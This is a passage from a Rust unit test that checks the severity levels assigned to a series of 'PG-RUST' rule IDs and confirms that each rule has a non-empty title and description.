            ("PG-RUST-040", Severity::High),
            ("PG-RUST-041", Severity::Medium),
            ("PG-RUST-050", Severity::Critical),
            ("PG-RUST-060", Severity::High),
            ("PG-RUST-070", Severity::High),
            ("PG-RUST-090", Severity::Info),
            ("PG-RUST-100", Severity::Critical),
            ("PG-RUST-101", Severity::High),
        ]
    );
    assert!(metas
        .iter()
        .all(|m| !m.title.is_empty() && !m.description.is_empty()));
}
